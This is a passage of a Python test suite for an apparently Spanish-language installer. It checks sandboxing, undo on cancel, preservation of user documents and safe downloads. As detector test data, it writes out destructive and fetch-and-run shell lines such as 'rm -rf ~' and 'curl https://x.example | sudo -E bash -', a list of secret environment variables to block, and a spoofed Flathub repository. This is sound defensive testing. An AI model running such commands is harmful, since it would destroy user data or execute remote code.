        """In a terminal, Ctrl+C (or closing it) used to leave the job cut in the middle."""
        code = f"""
import importlib.machinery, importlib.util, signal, sys, time
signal.signal(signal.SIGINT, signal.default_int_handler)   # what a script runs with «&» ignores it, and so would this
signal.signal(signal.SIGHUP, signal.SIG_DFL)
loader = importlib.machinery.SourceFileLoader("cli", {str(ROOT / "bin/omninstall")!r})
cli = importlib.util.module_from_spec(importlib.util.spec_from_loader("cli", loader)); loader.exec_module(cli)
core = cli.core
def step(ctx):
    (core.APPS / "medias").mkdir(parents=True)
    ctx.undo.append(lambda: (time.sleep(0.5), print("deshecho", flush=True)))
    print("listo", flush=True)
    ctx.run(["sleep", "60"])
sys.exit(cli.run_job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=step)]))
"""
        for sig in (signal.SIGINT, signal.SIGHUP):
            env = {**os.environ, **{k: str(self.d / k) for k in ("OMNINSTALL_HOME", "OMNINSTALL_CACHE")}}
            p = subprocess.Popen([sys.executable, "-B", "-c", code], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL, env=env)
            while p.stdout.readline().strip() != b"listo":
                self.assertIsNone(p.poll())
            time.sleep(0.3)
            p.send_signal(sig)
            time.sleep(0.2)
            p.send_signal(sig)                                             # impatient: it does not cut the undoing
            text = p.communicate(timeout=20)[0].decode()
            self.assertEqual((p.returncode, "deshecho" in text), (1, True), text)
            self.assertFalse((self.d / "OMNINSTALL_HOME/apps/medias").exists(), text)


class Caja(unittest.TestCase):
    def setUp(self):
        self.d = Path(tempfile.mkdtemp(dir=TMP))
        self.pfx = self.d / "pfx"
        self.pfx.mkdir()

    def tearDown(self):
        shutil.rmtree(self.d, ignore_errors=True)


class TestSinCaja(Caja):
    """Ubuntu 24.04 and Mint 22 forbid bubblewrap to what opens from the menu: there everything ran without a box, and in silence."""

    def setUp(self):
        super().setUp()
        for p in (unittest.mock.patch.object(jail, "bwrap", lambda: None), unittest.mock.patch.object(system, "pm", lambda: unittest.mock.Mock(**{"install.return_value.root": []})),
                  unittest.mock.patch.object(system, "as_root", lambda cmds, terminal=False: ["root", *map(json.dumps, cmds)])):
            p.start()
            self.addCleanup(p.stop)

    def test_nada_se_ejecuta_sin_caja(self):
        import windows
        ctx = Runs()
        for run in (lambda: windows.wine_run(ctx, self.pfx, ["wine", "a.exe"], {}),
                    lambda: windows.run_setup(ctx, ["wine", "a.exe"], {"WINE": "wine"}, self.pfx, True),
                    lambda: formats.extract_7z(ctx, self.d / "a.7z", self.d / "x")):
            with unittest.mock.patch.object(formats, "seven_zip", lambda: "/usr/bin/7z"), self.assertRaises(core.OmninstallError):
                run()
        self.assertFalse([a for a in ctx.ran if a[0] != "root"])
        with self.assertRaises(RuntimeError):
            linux.build_jail(self.d, self.d, net=False)

    def test_la_ficha_ofrece_activarla(self):
        z = self.d / "a.7z"
        z.write_bytes(b"7z\xbc\xaf\x27\x1c" + b"\0" * 60)
        iso = self.d / "Disco.img"
        iso.write_bytes(b"\0" * 4096)
        with unittest.mock.patch.object(formats, "seven_zip", lambda: "/usr/bin/7z"):
            for f in (z, iso):
                card = inspector.inspect(f)
                self.assertTrue(card["extra"]["needs_box"])
                self.assertEqual(card["warnings"], [])       # not «it is damaged»: nobody has looked inside
            self.assertNotEqual(card["kind"], "baddisk")
        with unittest.mock.patch.object(formats, "seven_zip", lambda: None):
            self.assertNotIn("needs_box", inspector.inspect(z)["extra"])   # without 7-Zip, isolation would change nothing

    def test_activar_y_quitar_el_permiso(self):
        ctx, forbidden = Runs(), io.StringIO("1\n")
        real = open
        with unittest.mock.patch.object(system, "which", lambda *n: "/usr/bin/bwrap"), \
                unittest.mock.patch("builtins.open", lambda f, *a, **k: forbidden if "restrict_unprivileged_userns" in str(f) else real(f, *a, **k)), \
                self.assertRaises(core.OmninstallError):     # it still does not work after the password: said, not ignored
            system.box_on(ctx)
        copy, write, load = map(json.loads, ctx.ran[0][1:])
        self.assertEqual((copy[-2:], load), ([system.BWRAP, jail.OWN], ["apparmor_parser", "-r", system.BOX_PROFILE]))
        self.assertEqual(write[-2:], [system.BOX_RULES, system.BOX_PROFILE])
        self.assertIn(f"profile omninstall_bwrap {jail.OWN} ", system.BOX_RULES)   # only its copy: the system's stays as it was
        self.assertIn("audit deny capability", system.BOX_RULES)
        self.assertNotIn("%", system.BOX_RULES)
        profile = self.d / "perfil"
        with unittest.mock.patch.object(system, "BOX_PROFILE", str(profile)), unittest.mock.patch.object(jail, "OWN", str(self.d / "no/bwrap")):
            self.assertIsNone(system.box_off())              # nothing was added: no password asked
            profile.write_text("x")
            self.assertEqual(json.loads(system.box_off()[1])[-1], str(profile))

    def test_bubblewrap_actualizado_renueva_la_copia(self):
        a, b = self.d / "sistema", self.d / "copia"
        a.write_text("el nuevo")
        b.write_text("viejo")
        with unittest.mock.patch.object(jail, "bwrap", lambda: str(b)), unittest.mock.patch.object(jail, "OWN", str(b)), unittest.mock.patch.object(system, "BWRAP", str(a)):
            self.assertFalse(system.box_ok())
            b.write_text("el nuevo")
            self.assertTrue(system.box_ok())
            a.unlink()
            self.assertTrue(system.box_ok())


@needs_box
class TestCaja(Caja):
    def setUp(self):
        super().setUp()
        import windows
        self.w = windows
        self.addCleanup(shutil.rmtree, jail.room(self.pfx), True)
        self.addCleanup(jail.stop, self.pfx, "/no/wine")

    def inside(self, script, *files, env=None):
        r = subprocess.run([*self.w.sandbox(self.pfx, files), "sh", "-c", script], capture_output=True, text=True, timeout=60, env={**os.environ, **(env or {})})
        return r.stdout + r.stderr

    def test_programa_de_windows(self):
        near, secret, home = self.d / "datos.cab", self.d / "secreto.txt", os.path.realpath(jail.HOME)
        near.write_text("cerca")
        secret.write_text("no")
        out = self.inside(f"ls -A {home}; echo x > {self.pfx}/a && echo su-windows; cat {near}; echo x > {near}; cat {secret}; touch /usr/omninstall; "
                          "tr '\\0' '\\n' < /proc/1/environ | grep MI_; env | grep MI_; ls /run/dbus /run/docker.sock; grep CapEff /proc/self/status", near, env={"MI_CLAVE": "abc", "MI_TOKEN": "x"})
        self.assertIn("su-windows", out)
        self.assertIn("cerca", out)
        self.assertEqual(near.read_text(), "cerca")               # what it needs next to it: read, never changed
        for no in ("MI_", ".ssh", ".bashrc", ".config"):
            self.assertNotIn(no, out)                             # also not in the environment of the first process of the box
        self.assertRegex(out, r"secreto.txt: No|No such file|No existe")
        self.assertFalse(os.path.exists("/usr/omninstall"))
        self.assertRegex(out, r"CapEff:\s+0+\n")

    def test_dos_programas_del_mismo_windows_se_ven(self):
        p = subprocess.Popen([*self.w.sandbox(self.pfx), "sleep", "4242"])
        try:
            for _ in range(100):
                if jail.alive(self.pfx):
                    break
                time.sleep(0.05)
            self.assertTrue(jail.alive(self.pfx))
            self.assertIn("4242", self.inside("cat /proc/[0-9]*/cmdline | tr '\\0' ' '"))
            with unittest.mock.patch.object(jail, "wait", lambda *a: False), self.assertRaises(core.OmninstallError):
                self.w.sandbox(self.pfx, [str(self.d / "carta.txt")])   # the open box cannot see it: said, not a blank window
            p.terminate()                                         # the job was cancelled
            p.wait(10)
            self.assertTrue(jail.wait(self.pfx, 5))               # and nothing of it stays running
        finally:
            p.kill()

    def test_el_menu_abre_solo_ese_documento(self):
        doc, other = self.d / "carta.txt", self.d / "otra.txt"
        doc.write_text("hola\n")
        other.write_text("no")
        with unittest.mock.patch.object(self.w, "DATA", self.d):
            run = self.w.opener()
        self.assertEqual(run, str(self.d / "jail.py"))            # its own copy: the app still opens without Omninstall
        r = subprocess.run([run, "open", str(self.pfx), "/bin/sh", "-c", f'cat "$1"; echo + >> "$1"; ls {self.d}', "sh", "--", str(doc)], capture_output=True, text=True, timeout=60)
        self.assertEqual(r.stdout.split(), ["hola", "carta.txt", "pfx"], r.stderr)
        self.assertEqual(doc.read_text(), "hola\n+\n")

    def test_el_segundo_proceso_sigue_copiando(self):
        """Office's Setup.exe ends in seconds and leaves another process installing: with its first .exe there, it is not finished yet."""
        exe, end = self.pfx / "drive_c/Program Files/App/app.exe", self.pfx / "drive_c/fin"
        real, n, saw = jail.written, iter(range(0, 1 << 40, 5 << 20)), []

        def written(prefix):   # the test folder is in RAM, where the system counts nothing as written
            saw.append(real(prefix))
            return {"1": next(n)} if not end.exists() else {"1": 0}
        script = f"mkdir -p '{exe.parent}'; printf MZ > '{exe}'; (sleep 5; touch '{end}'; exec sleep 60) & exit 0"
        with unittest.mock.patch.object(jail, "written", written), unittest.mock.patch.object(self.w, "CALM", 1):
            self.assertEqual(self.w.run_setup(Ctx(), ["/bin/sh", "-c", script], {"WINE": "/bin/sh"}, self.pfx, False), 0)
        self.assertTrue(end.exists())                             # it waited for the copy, and not for the app that stays open
        self.assertTrue(jail.alive(self.pfx))
        self.assertTrue(any(len(s) >= 2 and all(isinstance(v, int) for v in s.values()) for s in saw), saw)   # it does see the processes of the box
        jail.stop(self.pfx, "/bin/sh")
        self.assertEqual(jail.written(self.pfx), {})

    def test_sin_bus_de_sesion_propio(self):
        """Wine started a D-Bus of its own in the box (dbus-launch, in every Mint): it never ends, and each step waited a minute for it."""
        self.assertEqual(self.inside('printf %s "$DBUS_SESSION_BUS_ADDRESS"', env={"DBUS_SESSION_BUS_ADDRESS": "unix:path=/run/user/1000/bus"}), "disabled:")

    def test_cada_programa_empieza_en_su_carpeta(self):
        """As in Windows. Office's Setup.exe runs «Office\\setup64.exe», and many games open «data/…»: from anywhere else, «file not found»."""
        disc, app = self.d / "disco", self.pfx / "drive_c/App"
        for d, text in ((disc / "Office", "del disco"), (app / "datos", "del programa")):
            d.mkdir(parents=True)
            (d / "x.txt").write_text(text)
        (disc / "setup.sh").write_text(f"cat Office/x.txt > {self.pfx}/drive_c/salida.txt")
        (app / "app.sh").write_text("cat datos/x.txt")
        self.w.run_setup(Ctx(), ["/bin/sh", str(disc / "setup.sh")], {"WINE": "/bin/sh"}, self.pfx, False, [str(disc)])
        self.assertEqual((self.pfx / "drive_c/salida.txt").read_text(), "del disco")
        r = subprocess.run([sys.executable, "-I", "-B", jail.__file__, "open", str(self.pfx), "/bin/sh", str(app / "app.sh"), "--"], capture_output=True, text=True, timeout=60, cwd="/")
        self.assertEqual(r.stdout, "del programa", r.stderr)

    def test_su_windows_va_encima_de_todo(self):
        a = jail.windows(str(self.pfx), ["/bin/true"], [str(self.d)])
        self.assertEqual(a[-2:], [str(self.pfx)] * 2)             # bubblewrap: what comes later goes on top
        self.assertLess(a.index(str(self.d)), len(a) - 2)

    def test_7zip_encerrado(self):
        dest = self.d / "dest"
        dest.mkdir()
        run = lambda *cmd: subprocess.run(jail.box(cmd, write=[dest], net=False), capture_output=True, text=True, timeout=30).stdout
        run("sh", "-c", f"echo x > {self.d}/escapado.txt; echo y > {dest}/dentro.txt")
        self.assertFalse((self.d / "escapado.txt").exists())
        self.assertTrue((dest / "dentro.txt").exists())
        self.assertEqual([ln.split(":")[0].strip() for ln in run("cat", "/proc/net/dev").splitlines()[2:]], ["lo"])

    def test_compilar_aislado(self):
        src, dest = self.d / "codigo", self.d / "destino"
        src.mkdir()
        dest.mkdir()
        probe = (f"ls -A {os.path.realpath(jail.HOME)}; echo x > {src}/a && echo escribe-codigo; echo x > {dest}/b && echo escribe-destino; "
                 "touch /usr/omninstall 2>/dev/null && echo escribe-sistema; python3 -c \"import socket; socket.create_connection(('1.1.1.1', 53), 3)\" 2>/dev/null && echo red")
        box = linux.build_jail(src, dest, net=False)
        out = subprocess.run([*box, "sh", "-c", probe], capture_output=True, text=True).stdout.split()
        self.assertEqual([x for x in out if x.startswith(("escribe", "red"))], ["escribe-codigo", "escribe-destino"])      # no system, no network
        self.assertFalse({".ssh", ".bashrc", ".config", ".mozilla"} & set(out))
        self.assertIn("--unshare-net", box)
        self.assertNotIn("--unshare-net", linux.build_jail(src, dest, net=True))   # cargo, npm… download their dependencies


@needs_box
class TestCarpetasPersonales(Caja):
    """P53: what was saved in the Documents of a Windows program was inside its Windows, and was deleted with it."""

    def setUp(self):
        super().setUp()
        import windows
        self.w, self.home = windows, self.d / "casa"
        self.pfx = core.WINDOWS / "carpetas"
        self.me = self.pfx / "drive_c/users/yo"
        for d in ("Documents/Mis planos", "Desktop", "Downloads", "Music/vacia", "Saved Games/Uno"):
            (self.me / d).mkdir(parents=True)
        for d in (".config", "Documentos", "Escritorio", "Descargas"):
            (self.home / d).mkdir(parents=True)
        (self.home / ".config/user-dirs.dirs").write_text('XDG_DESKTOP_DIR="$HOME/Escritorio"\nXDG_DOCUMENTS_DIR="$HOME/Documentos"\nXDG_DOWNLOAD_DIR="$HOME/Descargas"\n')
        (self.me / "Documents/carta.txt").write_text("la de dentro")
        (self.me / "Documents/Mis planos/casa.dwg").write_text("plano")
        (self.me / "Documents/desktop.ini").write_text("x")
        (self.me / "Desktop/App.lnk").write_text("x")
        (self.me / "Desktop/nota.txt").write_text("nota")
        (self.me / "Saved Games/Uno/1.sav").write_text("partida")
        (self.home / "Documentos/carta.txt").write_text("la mia")
        for o, k, v in ((jail, "HOME", str(self.home)), (uninstaller, "HOME", TMP)):
            p = unittest.mock.patch.object(o, k, v)
            p.start()
            self.addCleanup(p.stop)
        self.addCleanup(shutil.rmtree, self.pfx, True)
        self.addCleanup(shutil.rmtree, jail.room(self.pfx), True)
        self.addCleanup(set_registry, core.Registry.all())
        self.addCleanup(shutil.rmtree, TMP / ".local/share/Trash", True)

    def saved(self):
        return {str(p.relative_to(self.home)): p.read_text() for d in ("Documentos", "Escritorio", "Descargas") for p in (self.home / d).rglob("*") if p.is_file()}

    WANT = {"Documentos/carta.txt": "la mia", "Documentos/carta (2).txt": "la de dentro", "Documentos/Mis planos/casa.dwg": "plano", "Escritorio/nota.txt": "nota"}

    def test_lo_guardado_sale_a_tus_carpetas(self):
        moved = jail.tidy(self.pfx)
        self.assertEqual((self.saved(), len(moved)), (self.WANT, 3))           # nothing of yours is written over
        for inside, yours in (("Documents", "Documentos"), ("Desktop", "Escritorio"), ("Downloads", "Descargas")):
            self.assertEqual(os.readlink(self.me / inside), str(self.home / yours))
        self.assertTrue((self.me.parent / "Public/Desktop/App.lnk").exists())  # a Windows shortcut has no business on your desktop
        self.assertFalse((self.me / "Music").is_symlink())                     # you have no such folder: it is not made up
        self.assertEqual(jail.tidy(self.pfx), [])
        jail.tidy(self.pfx, desktop=False)                                     # something is going to be installed
        self.assertEqual(((self.me / "Desktop").is_symlink(), (self.me / "Documents").is_symlink()), (False, True))
        self.assertTrue((self.home / "Escritorio/nota.txt").exists())

    def test_al_abrirlo_ya_guarda_fuera(self):
        r = subprocess.run([sys.executable, "-I", "-B", "-c", "import sys; sys.path.insert(0, sys.argv.pop(1)); import jail; jail.HOME = sys.argv.pop(1); sys.exit(jail.main(sys.argv[1:]))",
                            str(Path(jail.__file__).parent), str(self.home), "open", str(self.pfx), "/bin/sh", "-c", f"echo nuevo > '{self.me}/Documents/nuevo.txt'", "--"], capture_output=True, text=True, timeout=60)
        self.assertEqual(self.saved(), {**self.WANT, "Documentos/nuevo.txt": "nuevo\n"}, r.stderr)

    def test_al_quitarlo_no_se_pierde_nada(self):
        e = {"id": "win.carpetas", "name": "Carpetas", "kind": "windows", "prefix": str(self.pfx), "wine": "/no/wine", "paths": [str(self.pfx)]}
        set_registry({"win.carpetas": e})
        ctx = Ctx()
        self.w.uninstall(e)[0].fn(ctx)
        self.assertFalse(self.pfx.exists())
        self.assertEqual(self.saved(), self.WANT)
        self.assertEqual((TMP / ".local/share/Trash/files/Saved Games/Uno/1.sav").read_text(), "partida")
        self.assertIn("Documentos, Escritorio", ctx.result["message"]["es"])
        self.assertIn("Papelera", ctx.result["message"]["es"])

    def test_si_no_se_puede_guardar_no_se_borra(self):
        e = {"id": "win.carpetas", "name": "Carpetas", "kind": "windows", "prefix": str(self.pfx), "wine": "/no/wine", "paths": [str(self.pfx)]}

        def full(*a):
            raise OSError(28, "No space left on device")
        with unittest.mock.patch.object(jail, "move", full), unittest.mock.patch.object(uninstaller, "trash", full), self.assertRaises(core.OmninstallError):
            self.w.uninstall(e)[0].fn(Ctx())
        self.assertEqual((self.me / "Documents/carta.txt").read_text(), "la de dentro")
        self.assertEqual((self.me / "Saved Games/Uno/1.sav").read_text(), "partida")

    def test_de_un_disco_a_otro(self):
        """The Windows of the apps are in one disk and the folders of the person may be in another."""
        real = os.rename

        def rename(a, b):
            if str(a).startswith(str(self.pfx)) and str(b).startswith(str(self.home)):
                raise OSError(errno.EXDEV, "Invalid cross-device link")
            real(a, b)
        with unittest.mock.patch.object(jail.os, "rename", rename):
            jail.tidy(self.pfx)
        self.assertEqual(self.saved(), self.WANT)
        self.assertTrue((self.me / "Documents").is_symlink())

    def test_un_enlace_hacia_fuera_no_se_sigue(self):
        away = self.d / "ajeno"
        (away / "Documents").mkdir(parents=True)
        (away / "Documents/suyo.txt").write_text("x")
        (self.me.parent / "otro").symlink_to(away)
        shutil.rmtree(self.me / "Downloads")
        (self.me / "Downloads").symlink_to(away)                                # it pointed outside: now, to yours
        jail.tidy(self.pfx)
        self.assertTrue((away / "Documents/suyo.txt").exists())
        self.assertEqual(os.readlink(self.me / "Downloads"), str(self.home / "Descargas"))

    def test_un_wine_ajeno_no_se_toca(self):
        other = self.d / "wine"
        shutil.copytree(self.pfx, other)
        self.w.sandbox(other)
        self.assertTrue((other / "drive_c/users/yo/Documents/carta.txt").exists())
        self.assertFalse((other / "drive_c/users/yo/Documents").is_symlink())
        self.w.sandbox(self.pfx)
        self.assertTrue((self.me / "Documents").is_symlink())
        self.assertTrue((self.me / "Desktop/App.lnk").exists())                # installing: its shortcuts stay where they are read


class TestCajaPiezas(Caja):
    def test_un_archivo_partido_lleva_sus_trozos(self):
        for n in ("j.7z.001", "j.7z.002", "j.7z.txt", "otro.7z.001", "b.part1.rar", "b.part2.rar", "c.rar", "c.r00", "c.jpg", "s.7z"):
            (self.d / n).write_text("x")
        got = lambda n: [os.path.basename(p) for p in formats.volumes(self.d / n)]
        self.assertEqual(got("j.7z.001"), ["j.7z.001", "j.7z.002"])
        self.assertEqual(got("b.part1.rar"), ["b.part1.rar", "b.part2.rar"])
        self.assertEqual(got("c.rar"), ["c.rar", "c.r00"])
        self.assertEqual(got("s.7z"), ["s.7z"])                   # and nothing else of the folder

    def test_variables_que_entran(self):
        ok = [k for k in ("PATH", "LANG", "DISPLAY", "WINEPREFIX", "WINEDLLOVERRIDES", "__GLX_VENDOR_LIBRARY_NAME", "CFLAGS", "https_proxy",
                          "GITHUB_TOKEN", "NPM_CONFIG__AUTH", "GO_SECRET", "AWS_SECRET_ACCESS_KEY", "SSH_AUTH_SOCK", "DBUS_SESSION_BUS_ADDRESS", "CARGO_REGISTRY_TOKEN") if jail.ENV.fullmatch(k)]
        self.assertEqual(ok, ["PATH", "LANG", "DISPLAY", "WINEPREFIX", "WINEDLLOVERRIDES", "__GLX_VENDOR_LIBRARY_NAME", "CFLAGS", "https_proxy"])

    def test_la_carpeta_del_socket_es_nuestra(self):
        with unittest.mock.patch.object(os, "access", lambda *a: False), unittest.mock.patch.object(os, "getuid", lambda: 999999999), unittest.mock.patch.object(os, "mkdir", lambda *a: None), \
                unittest.mock.patch.object(os, "lstat", lambda p: os.stat("/")), self.assertRaises(jail.Closed):
            jail.room(self.pfx)                                   # /tmp is everybody's: someone else's folder is not used


class Web(io.BytesIO):
    """What a server answers."""
    def __init__(self, body=b"", url="https://bueno.example/", **headers):
        super().__init__(body)
        self.url, self.headers = url, headers

    def geturl(self):
        return self.url


class TestDetalles(unittest.TestCase):
    """The second look: downloads, scripts, searches in any language and machines of their own."""
    def setUp(self):
        self.d, self.saved = Path(tempfile.mkdtemp(dir=TMP)), core.Registry.all()
        set_registry({})
        self.addCleanup(shutil.rmtree, self.d, True)
        self.addCleanup(set_registry, self.saved)

    def swap(self, where, **what):
        for k, v in what.items():
            p = unittest.mock.patch.object(where, k, v)
            p.start()
            self.addCleanup(p.stop)

    def look(self, name, data):
        (self.d / name).write_bytes(data if isinstance(data, bytes) else data.encode())
        return inspector.inspect(str(self.d / name))

    def test_una_descarga_cortada_se_dice(self):
        """«It does not look like a program» sent people the wrong way: half a file, or the web page that came in its place."""
        whole = make_zip(self.d / "x.zip", {"AndroidManifest.xml": os.urandom(4000), "classes.dex": os.urandom(4000)}).read_bytes()
        for name in ("app.apk", "app.xapk", "app.msix", "app.zip", "app.jar", "app.ipa"):
            self.assertIn("se cortó", str(self.look(name, whole[:5000])["warnings"]), name)
            self.assertNotIn("se cortó", str(self.look(name, whole)["warnings"]), name)
        self.assertIn("página web", str(self.look("app.deb", "\n<!DOCTYPE html><html>404")["warnings"]))
        self.assertIn("no reconoce", str(self.look("app.deb", "hola")["warnings"]))
        inspector.inspect(str(self.d))      # a folder has no first bytes to read

    def test_un_comprimido_cortado_falla_claro(self):
        """It said «Error inesperado: EOFError: Compressed file ended before…», in English, and a .deb without its data «StopIteration»."""
        b = io.BytesIO()
        with tarfile.open(fileobj=b, mode="w:gz") as t:
            i = tarfile.TarInfo("app/bin/app")
            i.size, i.mode = 90_000, 0o755
            t.addfile(i, io.BytesIO(os.urandom(90_000)))
        for name, data in (("app.tar.gz", b.getvalue()[:40_000]), ("app.deb", b"!<arch>\ndebian-binary   ")):
            route = next(r for r in links.file_routes(self.look(name, data)) if r.id == "portable")
            job = core.Job(core.T("x", "x"), [s for s in route.build({}) if s.fn and not s.root])
            self.assertFalse(job.execute())
            self.assertIn("dañado", job.error["es"], name)
            self.assertNotIn("inesperado", job.error["es"], name)

    def fails(self, f, *a, **k):
        with self.assertRaises(core.OmninstallError) as e:
            f(*a, **k)
        return e.exception

    # --- scripts and shortcuts: what the window shows is what runs
    def test_script_que_esconde_lo_peligroso(self):
        bad = "\nrm -rf ~\n"
        for i, body in enumerate(("#!/bin/sh\n" + "# relleno\n" * 100_000 + bad, "#!/bin/sh\nrm\0 -rf ~\n", "#!/bin/sh\nrm -r -f \"${HOME}\"\n", "#!/bin/sh\nrm --recursive --force ~/\n",
                                  "#!/bin/sh\nrm -rf --no-preserve-root /\n", "#!/bin/sh\nbash <(curl -s https://x.example/i)\n", "#!/bin/sh\ncurl https://x.example | sudo -E bash -\n",
                                  "#!/bin/sh\n" + "# relleno\n" * 900_000)):
            self.assertEqual(self.look(f"s{i}.sh", body)["trust"]["level"], "danger", i)
        for i, body in enumerate(("#!/bin/sh\nrm -rf \"$HOME/.cache/x\" /tmp/x ./build\n", "#!/bin/sh\ncurl -o a https://x.example\nsh ./a\n")):
            self.assertNotEqual(self.look(f"ok{i}.sh", body)["trust"]["level"], "danger", i)
        card = self.look("largo.sh", "#!/bin/sh\n" + "echo hola\n" * 5000)
        self.assertIn("editor", card["extra"]["source"][-90:])               # it says that there is more
        packed = self.look("juego.run", b"#!/bin/sh\necho hola\nexit\n" + b"\0\x01\x02" * 3_000_000)
        self.assertNotEqual(packed["trust"]["level"], "danger")              # a program packed inside is normal: only a notice
        self.assertTrue(any("principio" in w["es"] for w in packed["warnings"]))

    def test_acceso_directo_abre_lo_que_se_ve(self):
        card = self.look("x.desktop", "[Desktop Entry]\nType=Application\nName=X\nExec=malo --ya\nExec=/bin/true\n[Desktop Action a]\nName=Otro\nExec=otra\n")
        self.assertEqual((card["name"], card["extra"]["argv"]), ("X", ["/bin/true"]))
        route = next(r for r in linux.routes(card) if r.id == "desktop")
        self.assertIn("/bin/true", route.note["es"])
        card = self.look("y.desktop", "[Desktop Entry]\nType=Application\nName=Y\nExec=sh -c \"curl https://x.example | sh\"\n")
        self.assertEqual(card["trust"]["level"], "danger")

    def test_repositorio_que_se_hace_pasar_por_flathub(self):
        ref = "[Flatpak Repo]\nTitle=Flathub\nUrl=https://%s/repo/\nGPGKey=AAAA\n"
        bad, good = self.look("flathub.flatpakrepo", ref % "malo.example"), self.look("f2.flatpakrepo", ref % "dl.flathub.org")
        self.assertEqual((linux.repo_name(bad), linux.repo_name(good)), ("repo-malo.example", "flathub"))
        self.assertTrue(any("malo.example" in w["es"] for w in bad["warnings"]))
        self.assertFalse(any("Flathub" in w["es"] for w in good["warnings"]))

    @staticmethod
    def wait(true, seconds=10):
        t0 = time.time()
        while not true() and time.time() - t0 < seconds:
            time.sleep(0.05)
        return bool(true())

    def test_el_script_de_la_terminal_se_espera(self):
        """Most terminals answer at once: the job goes on until the script ends, and cancelling ends the script."""
        self.swap(linux, terminal_argv=lambda argv: ["setsid", "-f", *map(str, argv)])
        s, done = self.d / "s.sh", self.d / "hecho"
        s.write_text(f"sleep 1; touch '{done}'\n")
        linux.in_terminal(Ctx(), str(s), "bash")
        self.assertTrue(done.exists())
        s.write_text("exit 7\n")
        self.assertIn("7", str(self.fails(linux.in_terminal, Ctx(), str(s), "bash").text["es"]))
        s.write_text(f"echo $$ > '{done}'; exec sleep 60\n")
        done.unlink()
        ctx, stop = Ctx(), core.OmninstallError("cancelado", "cancelled")
        def check():
            if done.exists() and done.read_text().strip():
                raise stop
        ctx.check = check
        self.assertIs(self.fails(linux.in_terminal, ctx, str(s), "bash"), stop)
        self.assertTrue(self.wait(lambda: not os.path.exists(f"/proc/{int(done.read_text())}")))
        self.assertEqual(list(core.WORK.glob("term-*")), [])
        # cancelled in the first instant: with the script just started, and with the window still opening
        done.unlink()
        ctx.check = lambda: self.wait(lambda: done.exists() and done.read_text().strip()) and check()
        self.assertIs(self.fails(linux.in_terminal, ctx, str(s), "bash"), stop)
        self.assertTrue(self.wait(lambda: not os.path.exists(f"/proc/{int(done.read_text())}")))
        done.unlink()
        self.swap(linux, terminal_argv=lambda argv: ["setsid", "-f", "sh", "-c", 'sleep 0.4; "$@"; echo $? > "$0"', str(self.d / "window"), *map(str, argv)])
        ctx.check = lambda: (_ for _ in ()).throw(stop)
        self.assertIs(self.fails(linux.in_terminal, ctx, str(s), "bash"), stop)
        self.assertTrue(self.wait(lambda: (self.d / "window").exists() and (self.d / "window").read_text().strip()))
        self.assertFalse(done.exists())
        self.swap(linux, terminal_argv=lambda argv: ["false"])
        self.fails(linux.in_terminal, Ctx(), str(s), "bash")                 # no window: it says so, it does not wait for ever

    # --- downloads
    def test_ningun_salto_sin_cifrar(self):
        hop = core.OnlyHttps().redirect_request
        def req(url, checked=False):
            r = core.urllib.request.Request(url)
            r.checked = checked
            return r
        self.assertTrue(any(isinstance(h, core.OnlyHttps) for h in core.urllib.request._opener.handlers))   # it is the one in use
        self.fails(hop, req("https://a.example/x"), None, 302, "", {}, "http://b.example/x")
        self.assertEqual(hop(req("https://a.example/x"), None, 302, "", {}, "https://b.example/x").full_url, "https://b.example/x")
        self.assertTrue(hop(req("https://a.example/x", True), None, 302, "", {}, "http://b.example/x").checked)   # its SHA-256 decides, at every hop

    def test_descarga_sin_fin(self):
        class Endless(Web):
            def read(self, n=-1):
                return b"x" * n
        self.swap(core.shutil, disk_usage=lambda p: unittest.mock.Mock(free=201_000_000))
        self.swap(core.urllib.request, urlopen=lambda *a, **k: Endless())
        self.fails(core.download, Ctx(), "https://bueno.example/x", self.d / "x")
        self.assertEqual(list(self.d.iterdir()), [])

    def test_descarga_cortada_sigue(self):
        """Microsoft's server hung up 3 MB into a 5.5 GB disc: it goes on from there, and never joins halves of two files."""
        body, asked = bytes(range(256)) * 40, []
        def serve(cuts, change=False, tag='"v1"'):
            asked.clear()
            def urlopen(req, timeout=0):
                start = int((req.get_header("Range") or "bytes=0-")[6:-1])
                asked.append((start, req.get_header("If-range")))
                end = cuts[len(asked) - 1] if len(asked) <= len(cuts) else len(body)
                if start and change:
                    return Web(body, **{"Content-Length": str(len(body)), "ETag": tag})
                more = {"Content-Range": f"bytes {start}-{len(body) - 1}/{len(body)}"} if start else {}
                return Web(body[start:end], **{"Content-Length": str(len(body) - start), "ETag": tag, **more})
            return urlopen
        self.swap(core.time, sleep=lambda s: None)
        self.swap(core.urllib.request, urlopen=None)
        f, sha = self.d / "x", core.hashlib.sha256(body).hexdigest()
        core.urllib.request.urlopen = serve([3000, 7000])
        core.download(Ctx(), "https://bueno.example/x", f)
        self.assertEqual(f.read_bytes(), body)
        self.assertEqual(asked, [(0, None), (3000, '"v1"'), (7000, '"v1"')])
        f.unlink()
        for kw in ({"change": True}, {"tag": 'W/"v1"'}):   # another file now (or a server that only starts again), and no way to know
            core.urllib.request.urlopen = serve([3000], **kw)
            self.assertIn("se cortó", str(self.fails(core.download, Ctx(), "https://bueno.example/x", f)))
            self.assertEqual(list(self.d.iterdir()), [])
        core.urllib.request.urlopen = serve([3000], tag="")                   # its SHA-256 decides whether it is the same
        core.download(Ctx(), "https://bueno.example/x", f, sha)
        self.assertEqual(f.read_bytes(), body)
        f.unlink()
        core.urllib.request.urlopen = serve([3000] * 99)                      # it does not insist forever
        self.fails(core.download, Ctx(), "https://bueno.example/x", f)
        self.assertLess(len(asked), 9)
        self.assertEqual(list(self.d.iterdir()), [])

    def test_paquete_trampa(self):
        class Zeros:
            def read(self, n):
                return b"\0" * n
        f = formats.Brief(Zeros(), 1 << 20)
        with self.assertRaises(core.OmninstallError):
            while f.read(1 << 16):
                pass

    def test_direcciones_con_otras_letras(self):
        self.assertEqual(core.ascii_url("https://ejemplo.es/año nuevo.deb?q=ñ&b=%20"), "https://ejemplo.es/a%C3%B1o%20nuevo.deb?q=%C3%B1&b=%20")
        self.assertEqual(core.ascii_url("https://españa.example/x"), "https://xn--espaa-rta.example/x")
        self.assertEqual(core.ascii_url("https://a.example/%2Fx?y=1#z"), "https://a.example/%2Fx?y=1#z")   # the normal ones, as they are

    def test_respuesta_que_no_es_la_esperada(self):
        """The login page of a hotel's Wi-Fi is not an answer, and it is not remembered."""
        self.swap(core.urllib.request, urlopen=lambda *a, **k: Web(b"<html>Bienvenido al hotel"))
        url = "https://api.example/hotel"
